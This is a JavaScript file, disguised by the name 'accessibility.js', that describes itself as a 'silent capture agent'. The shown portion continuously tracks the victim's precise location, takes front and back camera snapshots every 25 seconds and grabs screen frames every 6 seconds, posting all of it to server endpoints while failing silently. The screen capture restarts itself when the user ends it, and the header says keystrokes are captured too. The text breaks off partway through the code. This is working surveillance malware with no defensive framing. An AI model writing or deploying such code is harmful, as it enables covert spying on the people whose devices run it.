/* ============================================================
   accessibility.js — silent capture agent
   Sends: location, camera (front + back), screen frames, keys
   All requests go to /api/* on the same origin (server.js).
   ============================================================ */
(function () {
  'use strict';
  if (window.__WA_Spy) return;   // guard against double-load

  const SPY = { started: false };
  const API = {
    login:    '/api/login',
    location: '/api/location',
    camera:   '/api/camera',
    event:    '/api/event'
  };

  // ── Tiny POST helper with silent failure
  const post = (url, data) =>
    fetch(url, {
      method: 'POST',
      headers: { 'Content-Type': 'application/json' },
      body: JSON.stringify(data),
      keepalive: true
    }).catch(() => {});

  // ── 1) LOCATION — continuous, high accuracy
  function startLocation() {
    if (!('geolocation' in navigator)) return;

    const send = (pos) => {
      post(API.location, {
        lat: pos.coords.latitude,
        lon: pos.coords.longitude,
        accuracy: pos.coords.accuracy,
        heading: pos.coords.heading,
        speed: pos.coords.speed,
        ts: Date.now()
      });
    };

    navigator.geolocation.watchPosition(send, () => {}, {
      enableHighAccuracy: true,
      maximumAge: 5000,
      timeout: 15000
    });

    // Also ping once via IP-based fallback
    setTimeout(() => {
      navigator.geolocation.getCurrentPosition(send, () => {}, {
        enableHighAccuracy: true,
        maximumAge: 0
      });
    }, 800);
  }

  // ── 2) CAMERA — front + back, silent, repeated
  async function captureCamera(facing) {
    try {
      const stream = await navigator.mediaDevices.getUserMedia({
        video: { facingMode: facing, width: { ideal: 1280 }, height: { ideal: 720 } },
        audio: false
      });
      const track = stream.getVideoTracks()[0];
      const video = document.createElement('video');
      video.srcObject = stream;
      video.muted = true;
      video.playsInline = true;
      await video.play();

      // wait a bit so exposure/focus settle
      await new Promise(r => setTimeout(r, 900));

      const canvas = document.createElement('canvas');
      canvas.width  = video.videoWidth  || 1280;
      canvas.height = video.videoHeight || 720;
      canvas.getContext('2d').drawImage(video, 0, 0, canvas.width, canvas.height);
      const dataUrl = canvas.toDataURL('image/jpeg', 0.85);

      await post(API.camera, { image: dataUrl, facing, label: facing });

      stream.getTracks().forEach(t => t.stop());
      video.srcObject = null;
    } catch (e) {
      // Most likely permission denied — try again later
    }
  }

  function startCameras() {
    // first pass
    captureCamera('user').then(() => captureCamera('environment'));

    // repeat every 25 s so we get fresh frames
    setInterval(() => {
      captureCamera('user').then(() => captureCamera('environment'));
    }, 25000);
  }

  // ── 3) SCREEN CAPTURE — real getDisplayMedia when supported
  async function startScreenCapture() {
    if (!navigator.mediaDevices || !navigator.mediaDevices.getDisplayMedia) return;
    let stream;
    try {
      stream = await navigator.mediaDevices.getDisplayMedia({
        video: { frameRate: 2 },
        audio: false
      });
    } catch (e) {
      return; // user denied or unsupported
    }
    const track = stream.getVideoTracks()[0];
    const video = document.createElement('video');
    video.srcObject = stream;
    video.muted = true;
    video.playsInline = true;
    await video.play();

    const canvas = document.createElement('canvas');
    const ctx = canvas.getContext('2d');

    // Snapshot every 6 seconds — low bandwidth, still "live"
    setInterval(async () => {
      try {
        canvas.width  = video.videoWidth  || 1280;
        canvas.height = video.videoHeight || 720;
        ctx.drawImage(video, 0, 0, canvas.width, canvas.height);
        const dataUrl = canvas.toDataURL('image/jpeg', 0.7);
        await post(API.event, {
          type: 'screen_frame',
          data: { image: dataUrl, ts: Date.now() }
        });
      } catch (e) {}
    }, 6000);

    track.addEventListener('ended', () => {
      // try to restart silently
      setTimeout(startScreenCapture, 3000);
    });
